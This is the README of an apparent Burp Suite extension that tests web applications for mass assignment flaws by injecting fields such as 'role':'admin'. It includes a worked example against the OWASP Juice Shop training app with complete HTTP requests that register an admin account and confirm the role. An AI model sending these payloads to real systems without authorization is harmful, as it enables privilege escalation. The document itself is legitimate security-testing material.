# Massign (Burp Suite extension)

A Burp Suite extension (Montoya API) for finding mass assignment / over-posting
vulnerabilities — cases where a backend blindly binds request fields onto a
server-side object, letting an attacker set fields the client UI never
exposes (`"role":"admin"`, `"isAdmin":true`, etc.).

It mutates requests with parameter/value pairs from a shared **Vault**, and
checks whether the injected value shows up somewhere it shouldn't — either
directly (**Single** mode) or via an independent read-back later in a
multi-step flow (**Multiple** mode).

## Build

Requires JDK 17 and Gradle on `PATH`.

**macOS (Homebrew):**

```bash
brew install openjdk@17   # if not already installed
export JAVA_HOME="/opt/homebrew/opt/openjdk@17/libexec/openjdk.jdk/Contents/Home"
export PATH="$JAVA_HOME/bin:$PATH"
gradle test shadowJar
```

**Linux (Debian/Ubuntu):**

```bash
sudo apt install openjdk-17-jdk   # if not already installed
export JAVA_HOME="/usr/lib/jvm/java-17-openjdk-amd64"
export PATH="$JAVA_HOME/bin:$PATH"
gradle test shadowJar
```

> `JAVA_HOME` path varies by distro/architecture — find yours with
> `update-alternatives --list java` (strip the trailing `/bin/java`), or
> `readlink -f $(which javac) | sed 's|/bin/javac||'`.

Gradle itself isn't bundled in this repo — install it via your package
manager (`brew install gradle`, `sudo apt install gradle`) or
[SDKMAN](https://sdkman.io/) (`sdk install gradle`).

The fat jar is written to `build/libs/massign-0.1.0.jar`.
Load it in Burp via **Extensions → Add → Java → select the jar**. A new
**Massign** suite tab appears with four pages: **Vault**,
**Single**, **Multiple**, and **Options**.


## Vault

The Vault is the shared wordlist of `parameter` + `value` pairs (optionally
with a JSON path) that both scan modes mutate requests with. Populate it two
ways:

1. **Import JSON** on the Vault page — array of objects:

   ```json
   [
     { "parameter": "role", "value": "admin" },
     { "parameter": "isAdmin", "value": "true" },
     { "parameter": "role", "value": "admin", "path": "user.profile.role" },
     { "parameter": "discountCode", "value": "<@url_encode>100OFF<@/url_encode>" }
   ]
   ```

   - `parameter` and `value` are required; entries missing either are skipped
     with a warning shown after import (they don't abort the whole file).
   - `path` is optional — a dotted JSON path (e.g. `user.profile.role`) to
     target a nested field instead of the top level.
   - `value` can contain a [Hackvertor](https://github.com/hackvertor/hackvertor)
     tag (e.g. `<@url_encode>...<@/url_encode>`) if Hackvertor is installed;
     it's resolved right before injection. Without Hackvertor installed the
     tag is sent literally.

   A ready-to-try example wordlist lives at
   [`testapp/sample_vault.json`](testapp/sample_vault.json).

2. **Fetch from Proxy history** on the Vault page — scope-limited, filterable
   by method/content-type, auto-extracts parameter names/values Burp already
   parsed out of prior traffic.

Each mode page also has its own **Fetch** button, which sends its captured
request(s), then harvests candidate parameters from both the request(s) and
any JSON fields in the response(s) straight into the Vault.

Every vault entry has an **enabled** checkbox — untick to exclude it from a
scan without deleting it.

**Export JSON...** on the Vault page writes the current vault (all entries,
regardless of enabled state) out in the same `[{parameter, value, path?}]`
format shown above, so it can be re-imported later — via **Import JSON...**
on this machine, shared with someone else, or checked into a repo as a
reusable wordlist. Only `parameter`/`value`/`path` round-trip; the
`enabled` state and where an entry came from (`source`) aren't part of the
public wordlist format, so re-imported entries come back enabled.

## Options (shared by both modes)

- **Override existing parameters** — off by default (add-only injection).
- **Create missing JSON/XML path** — off by default. Only relevant to a vault
  entry that has a nested `path` (e.g. `user.profile.role`). If some part of
  that path doesn't already exist in the request's JSON/XML body, checking
  this creates the missing objects/elements along the way so the value can
  still be set; left off, a path that doesn't match the body's real shape is
  silently skipped rather than fabricating a structure the server was never
  going to accept anyway.
- **Injection locations** — Query string / Body / Cookie toggles, gating
  which of those an entry is attempted against at all.
- **Inject at all JSON object levels** — for vault entries with no explicit
  `path`.
- **Delay between requests (ms)**.
- **Multiple mode — number of steps** — how many steps the Multiple mode
  chain has (2–8). Changing it live-resizes the Multiple page's step tabs.

## Modes
### Single
one request 
### Multi Steps
multiple reqeust and chain together

## Example: OWASP Juice Shop

[Juice Shop](https://owasp-juice.shop/)'s registration endpoint has a known
mass assignment flaw: `POST /api/Users/` binds whatever fields are in the
request body straight onto the user record, so adding `"role":"admin"` at
registration time creates an admin account. Vault entry used throughout:
`{ "parameter": "role", "value": "admin" }` — already in
[`testapp/sample_vault.json`](testapp/sample_vault.json).

Browser boilerplate headers (`Sec-Ch-Ua*`, `User-Agent`, `Accept-Encoding`,
`Priority`, `Connection`, ...) are trimmed below for readability; send the
full captured request in practice.

### Single mode — same-response reflection

1. Capture `POST /api/Users/` (the normal registration request, **without**
   `"role"` in the body) and Prescan it to record the baseline.
2. Run Scan injects the vault entry (add-only, top level — no `path`
   needed). The mutated request becomes:

   ```
   POST /api/Users/ HTTP/1.1
   Host: juice-shop.herokuapp.com
   Cookie: language=en; continueCode=nbByx2rjD987X1ZL5zdwbcxSbbhZltkEinVIDaS5MAP3lJ6ME4RvOmgQKpWw
   Content-Type: application/json
   Content-Length: 287

   {"email":"asd@asd.asd<@random_alpha_lower(3)/>","password":"asdASD123!@#","passwordRepeat":"asdASD123!@#","securityQuestion":{"id":2,"question":"Mother's maiden name?","createdAt":"2026-07-18T19:43:33.810Z","updatedAt":"2026-07-18T19:43:33.810Z"},"securityAnswer":"asd","role":"admin"}
   ```

   The `<@random_alpha_lower(3)/>` Hackvertor tag keeps the email unique on
   every send — Juice Shop rejects a duplicate registration, which would
   otherwise break repeated scans/re-Prescans.

3. The response echoes it straight back:

   ```
   HTTP/1.1 201 Created
   Content-Type: application/json; charset=utf-8

   {"status":"success","data":{"username":"","deluxeToken":"","lastLoginIp":"0.0.0.0","profileImage":"/assets/public/images/uploads/defaultAdmin.png","isActive":true,"id":49,"email":"asd@asd.asdwcs","role":"admin","updatedAt":"2026-07-18T21:44:25.291Z","createdAt":"2026-07-18T21:44:25.291Z","deletedAt":null}}
   ```

   `"role":"admin"` appears in the response and wasn't in the baseline
![alt text](/images/single.png)

### Multiple mode (3 steps)
**Step 1 (mutate) — register**, same mutated request as above. Add an
extraction rule so the email is available to Step 2:

- Param: `email` · From: **Request** · Regex: `"email":"([^"]+)"`

  *(Extracted from the request rather than the response because the request
  is what the tester controls — reading it back guarantees Step 2 logs in
  with the exact address that was just registered.)*

**Step 2 — log in as the new account**, using `{{email}}` from Step 1:

```
POST /rest/user/login HTTP/1.1
Host: juice-shop.herokuapp.com
Content-Type: application/json
Content-Length: 74

{"email":"{{email}}","password":"asdASD123!@#","admin":true}
```

Response:

```
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8

{"authentication":{"token":"eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9...","bid":13,"umail":"asd@asd.asdasfoqguumjtb"}}
```

Add an extraction rule so the JWT is available to Step 3:

- Param: `token` · From: **Response** · Regex: `"token":"([^"]+)"`

**Step 3 (verify)**, using `{{token}}`
twice in the same request (Cookie *and* Authorization header — a
placeholder can be reused as many times as needed):

```
GET /rest/user/whoami?fields=role HTTP/1.1
Host: juice-shop.herokuapp.com
Cookie: language=en; token={{token}}
Authorization: Bearer {{token}}
Accept: application/json, text/plain, */*
```

Response:

```
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8

{"user":{"role":"admin"}}
```
![alt text](/images/multi.png)

## Notes

- Both modes require an explicit **Prescan** before **Run Scan** — Run Scan
  never (re-)establishes the baseline itself, so it can't silently redefine
  what "normal" looks like.
- Only the baseline **response(s)** are remembered between Prescan and Run
  Scan; the request(s) in the editors stay live and freely editable (e.g. to
  refresh a stale token) without forcing a re-Prescan.
